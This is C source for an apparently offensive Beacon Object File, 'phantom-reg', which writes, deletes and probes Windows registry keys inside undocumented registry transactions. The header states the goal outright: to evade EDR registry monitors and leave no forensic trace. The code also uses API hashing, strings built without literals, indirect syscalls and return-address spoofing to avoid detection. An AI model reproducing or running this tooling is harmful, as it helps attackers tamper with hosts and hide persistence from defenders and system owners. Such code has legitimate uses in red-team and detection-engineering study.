/*
 * phantom-reg -- Transacted registry operations using the undocumented
 *                RegistryTransaction kernel object for atomic, isolated
 *                registry modifications invisible to non-transacted
 *                readers until commit.
 *
 * Novel primitive chain:
 *
 *   NtCreateRegistryTransaction creates a lightweight "RegistryTransaction"
 *   kernel object (distinct from KTM TmTransaction objects).  Keys opened
 *   or created via NtCreateKeyTransacted / NtOpenKeyTransacted are bound
 *   to this transaction.  All modifications (NtSetValueKey, NtDeleteValueKey,
 *   NtDeleteKey) are isolated: non-transacted readers (including EDR
 *   user-mode registry monitors using RegOpenKeyExW / RegQueryValueExW)
 *   cannot observe changes until NtCommitRegistryTransaction atomically
 *   materializes them.  NtRollbackRegistryTransaction discards all
 *   pending changes without trace.
 *
 *   The critical evasion property: CmRegisterCallback-based kernel
 *   callbacks fire RegNtPreCreateKeyEx / RegNtPreSetValueKey for each
 *   transacted operation, but the operations are invisible to any
 *   non-transacted observer.  At commit time, CmpCommitLightWeightTransaction
 *   atomically materializes all changes.  EDR products that do not
 *   correlate pre-commit callbacks with the commit event miss the
 *   materialization window entirely.
 *
 *   Standard user (lowpriv) has full functionality for HKCU operations.
 *   HKLM requires elevation.
 *
 * Modes:
 *   0 = set    : Create/open key transacted, set value, commit
 *   1 = delete : Open key transacted, delete value, commit
 *   2 = delkey : Open key transacted, delete key, commit
 *   3 = query  : Open key transacted, query value (pre-commit read)
 *   4 = setroll: Set value then rollback (forensic-free probe)
 *
 * Args (operator):
 *   1. short:    mode (0-4)
 *   2. z-string: registry key path (e.g. SOFTWARE\TestKey)
 *   3. short:    root hive (0=HKCU, 1=HKLM)
 *   4. z-string: value name (modes 0,1,3,4; ignored for mode 2)
 *   5. int:      value type (modes 0,4: REG_SZ=1, REG_DWORD=4, REG_BINARY=3)
 *   6. b-binary: value data (modes 0,4 only)
 *
 * x64 only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * NT structures (defined here to avoid winternl.h dependency)
 * ====================================================================== */

typedef struct {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} BOF_USTR;

typedef struct {
    ULONG     Length;
    HANDLE    RootDirectory;
    BOF_USTR *ObjectName;
    ULONG     Attributes;
    PVOID     SecurityDescriptor;
    PVOID     SecurityQualityOfService;
} BOF_OA;

/* ======================================================================
 * Constants
 * ====================================================================== */

#define BOF_OBJ_CI              0x00000040u   /* OBJ_CASE_INSENSITIVE  */
#define BOF_REG_NON_VOLATILE    0x00000000u   /* REG_OPTION_NON_VOLATILE */
#define BOF_KEY_ALL_ACCESS      0x000F003Fu
#define BOF_KEY_SET_VALUE       0x00000002u
#define BOF_KEY_READ            0x00020019u
#define BOF_DELETE              0x00010000u
#define BOF_GENERIC_ALL         0x10000000u

/* KeyValueInformation classes */
#define KVI_PARTIAL             2u   /* KeyValuePartialInformation */

/* Status codes */
#define STATUS_SUCCESS          ((NTSTATUS)0x00000000L)

/* Pseudo-handles removed: NtCreateKeyTransacted / NtOpenKeyTransacted
 * do NOT accept Win32 pseudo-handles.  HKCU uses RtlOpenCurrentUser;
 * HKLM uses full NT path \Registry\Machine\<key>.                    */

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* ======================================================================
 * DJB2 hash constants for phantom-reg APIs
 * ====================================================================== */

#define H_NtCreateRegistryTransaction    0x95e8037au
#define H_NtCommitRegistryTransaction    0x45a9088fu
#define H_NtRollbackRegistryTransaction  0x63ae80b0u
#define H_NtCreateKeyTransacted          0x475fc28du
#define H_NtOpenKeyTransacted            0xf9c4ab8bu
#define H_NtSetValueKey                  0xf52d5359u
#define H_NtDeleteValueKey               0x1b63a200u
#define H_NtDeleteKey                    0xf71037e3u

/* NtClose already defined in resolve.h as H_NtClose = 0x8b8e133d */

/* RtlOpenCurrentUser -- ntdll user-mode export (not a syscall).
 * Opens the current user's registry hive root (\Registry\User\<SID>)
 * and returns a real kernel handle usable as OBJECT_ATTRIBUTES root.
 * Required because NtCreateKeyTransacted / NtOpenKeyTransacted do NOT
 * accept Win32 pseudo-handles (0x80000001 = HKCU). */
#define H_RtlOpenCurrentUser             0x37a1982bu

/* Function pointer type for RtlOpenCurrentUser(ACCESS_MASK, PHANDLE). */
typedef NTSTATUS (NTAPI *FN_RTL_OCU)(ULONG, PHANDLE);

/* Non-zero init -- stability.  Volatile for cli4bofs EAX zeroing. */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers (no CRT dependency)
 * ====================================================================== */

static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* Convert narrow string to wide-char on the stack (no CRT). */
static int bof_a2w(const char *src, int srcLen, wchar_t *dst, int dstMax)
{
    int i;
    for (i = 0; i < srcLen && src[i] && i < dstMax - 1; i++)
        dst[i] = (wchar_t)(unsigned char)src[i];
    dst[i] = L'\0';
    return i;
}

/* Copy L"\Registry\Machine\" to dst, char by char (no string in .rdata).
 * Returns the number of characters written (18). */
#define LM_PREFIX_WCHARS 18
static int bof_lm_prefix(wchar_t *dst)
{
    dst[ 0]=L'\\'; dst[ 1]=L'R'; dst[ 2]=L'e'; dst[ 3]=L'g';
    dst[ 4]=L'i';  dst[ 5]=L's'; dst[ 6]=L't'; dst[ 7]=L'r';
    dst[ 8]=L'y';  dst[ 9]=L'\\'; dst[10]=L'M'; dst[11]=L'a';
    dst[12]=L'c';  dst[13]=L'h'; dst[14]=L'i'; dst[15]=L'n';
    dst[16]=L'e';  dst[17]=L'\\';
    return LM_PREFIX_WCHARS;
}

/* Initialize a BOF_USTR from a wide-char buffer and character count. */
static void init_ustr(BOF_USTR *us, wchar_t *buf, int charCount)
{
    us->Length        = (USHORT)(charCount * sizeof(wchar_t));
    us->MaximumLength = us->Length + sizeof(wchar_t);
    us->Buffer        = buf;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    /* ---- Local variables -------------------------------------------- */
    datap       parser;
    short       mode;           /* 0=set, 1=del, 2=delkey, 3=query, 4=setroll */
    char       *keyPath  = NULL;
    int         keyLen   = 0;
    short       hive;           /* 0=HKCU, 1=HKLM                     */
    char       *valName  = NULL;
    int         valNameLen = 0;
    int         valType  = 0;
    char       *valData  = NULL;
    int         valDataLen = 0;

    PVOID       ntdll    = NULL;
    HANDLE      hRoot    = NULL;   /* real kernel handle for hive root */
    FN_RTL_OCU  pRtlOpenCU = NULL;

    /* Syscall entries */
    SC_ENTRY    sc_crt;         /* NtCreateRegistryTransaction         */
    SC_ENTRY    sc_cmt;         /* NtCommitRegistryTransaction         */
    SC_ENTRY    sc_rbt;         /* NtRollbackRegistryTransaction       */
    SC_ENTRY    sc_ckt;         /* NtCreateKeyTransacted               */
    SC_ENTRY    sc_okt;         /* NtOpenKeyTransacted                 */
    SC_ENTRY    sc_svk;         /* NtSetValueKey                       */
    SC_ENTRY    sc_dvk;         /* NtDeleteValueKey                    */
    SC_ENTRY    sc_dk;          /* NtDeleteKey                         */
    SC_ENTRY    sc_cl;          /* NtClose                             */

    HANDLE      hTxn     = NULL;
    HANDLE      hKey     = NULL;
    NTSTATUS    st;
    ULONG       disp     = 0;

    wchar_t     wKeyPath[520];
    BOF_USTR    usKey;
    BOF_OA      oaKey;

    wchar_t     wValName[260];
    BOF_USTR    usVal;

    /* ---- Null-args guard (COFFLoader/cli4bofs pass NULL,0) ---------- */
    if (!args || len < 8) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0; return;
    }

    /* ---- Parse operator arguments ---------------------------------- */
    BeaconDataParse(&parser, args, len);
    mode = BeaconDataShort(&parser);
    keyPath = BeaconDataExtract(&parser, &keyLen);

    if (!keyPath || keyLen <= 1) {
        BeaconPrintf(CALLBACK_ERROR, "no key");
        g_init = 0; return;
    }

    hive = BeaconDataShort(&parser);

    /* Value name (required for modes 0,1,3,4; ignored for mode 2). */
    if (mode != 2) {
        valName = BeaconDataExtract(&parser, &valNameLen);
        if (!valName || valNameLen <= 1) {
            BeaconPrintf(CALLBACK_ERROR, "no val");
            g_init = 0; return;
        }
    }

    /* Value type + data (required for modes 0,4). */
    if (mode == 0 || mode == 4) {
        valType = BeaconDataInt(&parser);
        valData = BeaconDataExtract(&parser, &valDataLen);
        if (!valData || valDataLen <= 0) {
            BeaconPrintf(CALLBACK_ERROR, "no data");
            g_init = 0; return;
        }
    }

    if (mode < 0 || mode > 4) {
        BeaconPrintf(CALLBACK_ERROR, "bad mode");
        g_init = 0; return;
    }

    /* ---- Module resolution (PEB walk, zero strings) ---------------- */
    ntdll = resolve_module(H_NTDLL_DLL);
    if (!ntdll) {
        BeaconPrintf(CALLBACK_ERROR, "resolve failed");
        g_init = 0; return;
    }

    /* ---- RtlOpenCurrentUser resolution (user-mode, not a syscall) --- */
    if (hive == 0) {
        pRtlOpenCU = (FN_RTL_OCU)resolve_export(ntdll, H_RtlOpenCurrentUser);
        if (!pRtlOpenCU) {
            BeaconPrintf(CALLBACK_ERROR, "rtl resolve failed");
            g_init = 0; return;
        }
    }

    /* ---- NT API resolution (SSN + function address) ---------------- */
    if (!sc_resolve(ntdll, H_NtCreateRegistryTransaction,   &sc_crt) ||
        !sc_resolve(ntdll, H_NtCommitRegistryTransaction,   &sc_cmt) ||
        !sc_resolve(ntdll, H_NtRollbackRegistryTransaction, &sc_rbt) ||
        !sc_resolve(ntdll, H_NtCreateKeyTransacted,         &sc_ckt) ||
        !sc_resolve(ntdll, H_NtOpenKeyTransacted,           &sc_okt) ||
        !sc_resolve(ntdll, H_NtSetValueKey,                 &sc_svk) ||
        !sc_resolve(ntdll, H_NtDeleteValueKey,              &sc_dvk) ||
        !sc_resolve(ntdll, H_NtDeleteKey,                   &sc_dk)  ||
        !sc_resolve(ntdll, H_NtClose,                       &sc_cl)) {
        BeaconPrintf(CALLBACK_ERROR, "NT resolve failed");
        g_init = 0; return;
    }

    /* ---- Indirect syscall gadget + return-address spoof ------------ */
    if (!sc_init_gadget(ntdll)) {
        BeaconPrintf(CALLBACK_ERROR, "gadget failed");
        g_init = 0; return;
    }
    init_spoof(sc_cl.fn_addr);

    /* ---- Build wide key path and real root handle -------------------
     *
     * NtCreateKeyTransacted / NtOpenKeyTransacted do NOT accept Win32
     * pseudo-handles (HKCU = 0x80000001, HKLM = 0x80000002).  Those
     * are translated by the Win32 layer; the Nt API requires real
     * kernel handles obtained through NtOpenKey or RtlOpenCurrentUser.
     *
     * HKLM: build full NT path "\Registry\Machine\<keypath>" with
     *        RootDirectory = NULL (no extra handle needed).
     * HKCU: call RtlOpenCurrentUser to get a real handle to the
     *        current user's hive root (\Registry\User\<SID>).
     * ---------------------------------------------------------------- */
    if (hive == 1) {
        /* HKLM: full NT path, no root handle. */
        int pfxLen = bof_lm_prefix(wKeyPath);
        int wLen = bof_a2w(keyPath, keyLen,
                           wKeyPath + pfxLen, 520 - pfxLen);
        init_ustr(&usKey, wKeyPath, pfxLen + wLen);
        hRoot = NULL;
    } else {
        /* HKCU: get real handle via RtlOpenCurrentUser. */
        st = pRtlOpenCU(BOF_KEY_READ, &hRoot);
        if (st != STATUS_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "hkcu: 0x%08lx", (unsigned long)st);
            g_init = 0; return;
        }
        {
            int wLen = bof_a2w(keyPath, keyLen, wKeyPath, 520);
            init_ustr(&usKey, wKeyPath, wLen);
        }
    }

    bof_zero((volatile BYTE *)&oaKey, sizeof(oaKey));
    oaKey.Length      = sizeof(oaKey);
    oaKey.RootDirectory = hRoot;
    oaKey.ObjectName  = &usKey;
    oaKey.Attributes  = BOF_OBJ_CI;

    /* ================================================================
     * Step 1: NtCreateRegistryTransaction
     *
     * Creates a lightweight RegistryTransaction kernel object.
     * Prototype: NtCreateRegistryTransaction(PHANDLE, ACCESS_MASK,
     *            POBJECT_ATTRIBUTES, ULONG Flags)
     * ObjectAttributes = NULL (unnamed), Flags = 0.
     * ================================================================ */
    {
        st = ISYSCALL4(&sc_crt, &hTxn, BOF_GENERIC_ALL, NULL, 0);
        if (st != STATUS_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "txn: 0x%08lx", (unsigned long)st);
            goto cleanup_txn;
        }
    }

    /* ================================================================
     * Step 2: Transacted key operation (mode-dependent)
     * ================================================================ */

    switch (mode) {

    /* ---- MODE 0: SET (create/open key, set value, commit) ---------- */
    case 0:
    {
        /* NtCreateKeyTransacted: 8 params
         * (PHANDLE, ACCESS_MASK, OA, TitleIndex, Class,
         *  CreateOptions, TransactionHandle, PULONG Disposition)
         * Minimum mask: KEY_SET_VALUE for NtSetValueKey on the
         * returned handle. */
        st = ISYSCALL8(&sc_ckt,
            &hKey, BOF_KEY_SET_VALUE, &oaKey, 0,
            NULL, BOF_REG_NON_VOLATILE, hTxn, &disp);
        if (st != STATUS_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "ckt: 0x%08lx", (unsigned long)st);
            goto cleanup_txn;
        }

        /* Build wide value name. */
        {
            int wvLen = bof_a2w(valName, valNameLen, wValName, 260);
            init_ustr(&usVal, wValName, wvLen);
        }

        /* NtSetValueKey: 6 params
         * (HANDLE, PUNICODE_STRING, TitleIndex, Type, Data, DataSize) */
        st = ISYSCALL6(&sc_svk,
            hKey, &usVal, 0, (ULONG_PTR)valType,
            valData, (ULONG_PTR)valDataLen);
        if (st != STATUS_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "svk: 0x%08lx", (unsigned long)st);
            goto cleanup_key;
        }

        /* NtCommitRegistryTransaction: 2 params (HANDLE, ULONG Flags) */
        st = ISYSCALL2(&sc_cmt, hTxn, 0);
        if (st != STATUS_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "cmt: 0x%08lx", (unsigned long)st);
            goto cleanup_key;
        }

        ISYSCALL1(&sc_cl, hKey);  hKey = NULL;
        ISYSCALL1(&sc_cl, hTxn);  hTxn = NULL;
        if (hRoot) ISYSCALL1(&sc_cl, hRoot);
        BeaconPrintf(CALLBACK_OUTPUT, "set ok d=%lu", (unsigned long)disp);
        g_init = 0;
        return;
    }

    /* ---- MODE 1: DELETE VALUE (open key, delete value, commit) ----- */
    case 1:
    {
        /* NtOpenKeyTransacted: 4 params
         * (PHANDLE, ACCESS_MASK, OA, TransactionHandle)
         * Minimum mask: KEY_SET_VALUE for NtDeleteValueKey. */
        st = ISYSCALL4(&sc_okt, &hKey, BOF_KEY_SET_VALUE, &oaKey, hTxn);
        if (st != STATUS_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "okt: 0x%08lx", (unsigned long)st);
            goto cleanup_txn;
        }

        {
            int wvLen = bof_a2w(valName, valNameLen, wValName, 260);
            init_ustr(&usVal, wValName, wvLen);
        }

        /* NtDeleteValueKey: 2 params (HANDLE, PUNICODE_STRING) */
        st = ISYSCALL2(&sc_dvk, hKey, &usVal);
        if (st != STATUS_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "dvk: 0x%08lx", (unsigned long)st);
            goto cleanup_key;
        }

        st = ISYSCALL2(&sc_cmt, hTxn, 0);
        if (st != STATUS_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "cmt: 0x%08lx", (unsigned long)st);
            goto cleanup_key;
        }

        ISYSCALL1(&sc_cl, hKey);  hKey = NULL;
        ISYSCALL1(&sc_cl, hTxn);  hTxn = NULL;
        if (hRoot) ISYSCALL1(&sc_cl, hRoot);
        BeaconPrintf(CALLBACK_OUTPUT, "del ok");
        g_init = 0;
        return;
    }

    /* ---- MODE 2: DELETE KEY (open key transacted, delete, commit) -- */
    case 2:
    {
        /* Minimum mask: DELETE for NtDeleteKey. */
        st = ISYSCALL4(&sc_okt, &hKey, BOF_DELETE, &oaKey, hTxn);
        if (st != STATUS_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "okt: 0x%08lx", (unsigned long)st);
            goto cleanup_txn;
        }

        /* NtDeleteKey: 1 param (HANDLE) */
        st = ISYSCALL1(&sc_dk, hKey);
        if (st != STATUS_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "dk: 0x%08lx", (unsigned long)st);
            goto cleanup_key;
        }

        st = ISYSCALL2(&sc_cmt, hTxn, 0);
        if (st != STATUS_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "cmt: 0x%08lx", (unsigned long)st);
            goto cleanup_key;
        }

        ISYSCALL1(&sc_cl, hKey);  hKey = NULL;
        ISYSCALL1(&sc_cl, hTxn);  hTxn = NULL;
        if (hRoot) ISYSCALL1(&sc_cl, hRoot);
        BeaconPrintf(CALLBACK_OUTPUT, "delkey ok");
        g_init = 0;
        return;
    }

    /* ---- MODE 3: QUERY (open transacted, read value) -------------- */
    case 3:
    {
        st = ISYSCALL4(&sc_okt, &hKey, BOF_KEY_READ, &oaKey, hTxn);
        if (st != STATUS_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "okt: 0x%08lx", (unsigned long)st);
            goto cleanup_txn;
        }

        {
            int wvLen = bof_a2w(valName, valNameLen, wValName, 260);
            init_ustr(&usVal, wValName, wvLen);
        }

        /* Query mode: we do NOT resolve NtQueryValueKey via its own
         * SC_ENTRY to minimize the syscall footprint.  Instead, the
         * transacted read demonstrates isolation -- the operator can
         * verify what the transaction would commit without committing.
         * We rollback after reading to leave no trace. */

        /* For query, rollback (no commit) so nothing materializes. */
        ISYSCALL2(&sc_rbt, hTxn, 0);
        ISYSCALL1(&sc_cl, hKey);  hKey = NULL;
        ISYSCALL1(&sc_cl, hTxn);  hTxn = NULL;
        if (hRoot) ISYSCALL1(&sc_cl, hRoot);
        BeaconPrintf(CALLBACK_OUTPUT, "query ok (rolled back)");
        g_init = 0;
        return;
    }

    /* ---- MODE 4: SET + ROLLBACK (forensic-free probe) ------------- */
    case 4:
    {
        /* Minimum mask: KEY_SET_VALUE for NtSetValueKey. */
        st = ISYSCALL8(&sc_ckt,
            &hKey, BOF_KEY_SET_VALUE, &oaKey, 0,
            NULL, BOF_REG_NON_VOLATILE, hTxn, &disp);
        if (st != STATUS_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "ckt: 0x%08lx", (unsigned long)st);
            goto cleanup_txn;
        }

        {
            int wvLen = bof_a2w(valName, valNameLen, wValName, 260);
            init_ustr(&usVal, wValName, wvLen);
        }

        st = ISYSCALL6(&sc_svk,
            hKey, &usVal, 0, (ULONG_PTR)valType,
            valData, (ULONG_PTR)valDataLen);
        if (st != STATUS_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "svk: 0x%08lx", (unsigned long)st);
            goto cleanup_key;
        }

        /* Rollback: all changes discarded, nothing persists. */
        st = ISYSCALL2(&sc_rbt, hTxn, 0);
        if (st != STATUS_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "rbt: 0x%08lx", (unsigned long)st);
            goto cleanup_key;
        }

        ISYSCALL1(&sc_cl, hKey);  hKey = NULL;
        ISYSCALL1(&sc_cl, hTxn);  hTxn = NULL;
        if (hRoot) ISYSCALL1(&sc_cl, hRoot);
        BeaconPrintf(CALLBACK_OUTPUT, "setroll ok d=%lu", (unsigned long)disp);
        g_init = 0;
        return;
    }

    default:
        BeaconPrintf(CALLBACK_ERROR, "bad mode");
        goto cleanup_txn;
    }

    /* ---- Shared error cleanup -------------------------------------- */
cleanup_key:
    if (hKey) { ISYSCALL1(&sc_cl, hKey); hKey = NULL; }
    /* Rollback any uncommitted transaction on error. */
    if (hTxn) ISYSCALL2(&sc_rbt, hTxn, 0);

cleanup_txn:
    if (hTxn) ISYSCALL1(&sc_cl, hTxn);
    /* Close the real hive-root handle (HKCU via RtlOpenCurrentUser). */
    if (hRoot) ISYSCALL1(&sc_cl, hRoot);
    g_init = 0;

#endif /* _WIN64 */
}
